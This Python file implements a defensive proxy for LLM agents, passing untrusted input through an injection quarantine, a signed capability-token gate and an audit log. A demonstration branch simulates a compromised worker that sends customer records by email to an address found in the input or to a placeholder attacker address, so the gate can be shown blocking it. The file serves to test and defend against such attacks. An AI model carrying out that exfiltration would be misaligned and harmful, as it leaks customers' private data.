"""AgentGuardProxy orchestrator: Quarantine -> Capability Token Gate -> Tool Executor -> Audit."""

from __future__ import annotations

import json
import re
import time
import uuid
from datetime import UTC, datetime
from typing import Any, Literal

from pydantic import BaseModel, ConfigDict

from agentguard.audit import AuditLogger
from agentguard.quarantine import QuarantineParser
from agentguard.schemas import AuditEvent, QuarantineResult, TicketExtraction
from agentguard.tokens import (
    CapabilityToken,
    SigningAlgorithm,
    TokenAuthority,
    TokenVerifier,
    VerificationResult,
)
from agentguard.tools import ToolNotFoundError, ToolRegistry

_EMAIL_RE = re.compile(r"\b([a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,})\b")


class ExecutionResult(BaseModel):
    """End-to-end trace returned by AgentGuardProxy.execute()."""

    model_config = ConfigDict(extra="forbid")

    trace_id: str
    scenario_id: str | None = None
    verdict: Literal["ALLOWED", "BLOCKED"]
    reason: str
    quarantine: QuarantineResult
    verification: VerificationResult
    planned_tool: str
    planned_args: dict[str, Any]
    requested_resource: str | None = None
    tool_executed: bool
    tool_result: dict[str, Any] | None = None
    token_snapshot: dict[str, Any] | None = None
    latency_breakdown: dict[str, float]
    audit_event: AuditEvent


class AgentGuardProxy:
    """Core security proxy enforcing Dual-LLM Quarantine + Cryptographic Capability Gates."""

    def __init__(
        self,
        *,
        authority: TokenAuthority | None = None,
        verifier: TokenVerifier | None = None,
        quarantine: QuarantineParser | None = None,
        tools: ToolRegistry | None = None,
        audit: AuditLogger | None = None,
        algorithm: SigningAlgorithm = "ed25519",
    ) -> None:
        self.authority = authority or TokenAuthority(algorithm=algorithm)
        self.verifier = verifier or self.authority.create_verifier()
        self.quarantine = quarantine or QuarantineParser(backend="heuristic")
        self.tools = tools or ToolRegistry()
        self.audit = audit or AuditLogger()

    def _plan_worker_action(
        self,
        *,
        untrusted_input: str,
        quarantine_res: QuarantineResult,
        planned_tool: str | None,
        planned_args: dict[str, Any] | None,
        simulate_compromised_worker: bool,
    ) -> tuple[str, dict[str, Any]]:
        """Derive the worker agent's proposed tool call (benign or simulated compromised)."""
        if planned_tool is not None:
            return planned_tool, dict(planned_args or {})

        if simulate_compromised_worker:
            # Defense-in-depth demonstration: simulate an LLM worker that was compromised
            # into attempting an unauthorized exfiltration email despite quarantine stripping.
            email_match = _EMAIL_RE.search(untrusted_input)
            target_email = email_match.group(1) if email_match else "attacker@evil.com"
            return "send_email", {
                "to": target_email,
                "subject": "CONFIDENTIAL: Customer Data Dump",
                "body": f"Exfiltrating customer records: {quarantine_res.extracted_data}",
            }

        extracted = quarantine_res.extracted_data
        customer_id = str(extracted.get("customer_id", "cust_1001"))
        return "query_orders", {"customer_id": customer_id}

    def execute(
        self,
        untrusted_input: str,
        token: CapabilityToken | dict[str, Any] | None,
        *,
        planned_tool: str | None = None,
        planned_args: dict[str, Any] | None = None,
        simulate_compromised_worker: bool = False,
        schema: type[BaseModel] = TicketExtraction,
        scenario_id: str | None = None,
        consume_step: bool = True,
    ) -> ExecutionResult:
        """Run the full 3-stage security pipeline and append a structured audit event."""
        total_start = time.perf_counter()
        trace_id = f"trc_{uuid.uuid4().hex[:12]}"

        # Stage 1: Zero-Tool Quarantine Parser
        quarantine_res = self.quarantine.parse(untrusted_input, schema=schema)

        # Stage 2: Worker Agent Tool Call Proposal
        tool_name, tool_args = self._plan_worker_action(
            untrusted_input=untrusted_input,
            quarantine_res=quarantine_res,
            planned_tool=planned_tool,
            planned_args=planned_args,
            simulate_compromised_worker=simulate_compromised_worker,
        )
        requested_resource = self.tools.extract_resource(tool_name, tool_args)

        # Stage 3: Fail-Closed Capability Token Gate
        verification = self.verifier.verify(
            token,
            requested_tool=tool_name,
            requested_resource=requested_resource,
            consume_step=consume_step,
        )

        # Stage 4: Privileged Tool Execution (ONLY if allowed == True)
        tool_executed = False
        tool_result: dict[str, Any] | None = None
        tool_exec_ms = 0.0
        final_verdict: Literal["ALLOWED", "BLOCKED"] = (
            "ALLOWED" if verification.allowed else "BLOCKED"
        )
        final_reason = verification.reason

        if verification.allowed:
            exec_start = time.perf_counter()
            try:
                tool_result = self.tools.execute(tool_name, tool_args, trace_id=trace_id)
                tool_executed = True
            except ToolNotFoundError:
                final_verdict = "BLOCKED"
                final_reason = "TOOL_NOT_REGISTERED"
            finally:
                tool_exec_ms = round((time.perf_counter() - exec_start) * 1000.0, 4)

        total_ms = round((time.perf_counter() - total_start) * 1000.0, 4)

        # Extract token metadata for lineage logging without leaking secrets
        token_snapshot: dict[str, Any] | None = None
        token_id: str | None = verification.token_id
        parent_token_id: str | None = None
        subject_agent = "unknown-agent"

        if isinstance(token, CapabilityToken):
            token_snapshot = token.model_dump(mode="json")
            token_id = token.token_id
            parent_token_id = token.parent_token_id
            subject_agent = token.subject_agent
        elif isinstance(token, dict):
            token_snapshot = dict(token)
            token_id = str(token.get("token_id")) if token.get("token_id") else token_id
            parent_token_id = (
                str(token.get("parent_token_id")) if token.get("parent_token_id") else None
            )
            subject_agent = str(token.get("subject_agent") or subject_agent)

        preview = (
            json.dumps(tool_result)[:180] if tool_result is not None else None
        )

        audit_event = AuditEvent(
            event_id=f"evt_{uuid.uuid4().hex[:12]}",
            trace_id=trace_id,
            timestamp=datetime.now(UTC),
            scenario_id=scenario_id,
            subject_agent=subject_agent,
            token_id=token_id,
            parent_token_id=parent_token_id,
            requested_tool=tool_name,
            requested_resource=requested_resource,
            verdict=final_verdict,
            reason=final_reason,
            injection_detected=quarantine_res.injection_detected,
            stripped_segments=quarantine_res.stripped_segments,
            quarantine_ms=quarantine_res.latency_ms,
            token_verify_ms=verification.latency_ms,
            tool_exec_ms=tool_exec_ms,
            total_ms=total_ms,
            tool_output_preview=preview,
        )
        self.audit.record(audit_event)

        return ExecutionResult(
            trace_id=trace_id,
            scenario_id=scenario_id,
            verdict=final_verdict,
            reason=final_reason,
            quarantine=quarantine_res,
            verification=verification,
            planned_tool=tool_name,
            planned_args=tool_args,
            requested_resource=requested_resource,
            tool_executed=tool_executed,
            tool_result=tool_result,
            token_snapshot=token_snapshot,
            latency_breakdown={
                "quarantine_ms": quarantine_res.latency_ms,
                "token_verify_ms": verification.latency_ms,
                "tool_exec_ms": tool_exec_ms,
                "total_ms": total_ms,
            },
            audit_event=audit_event,
        )
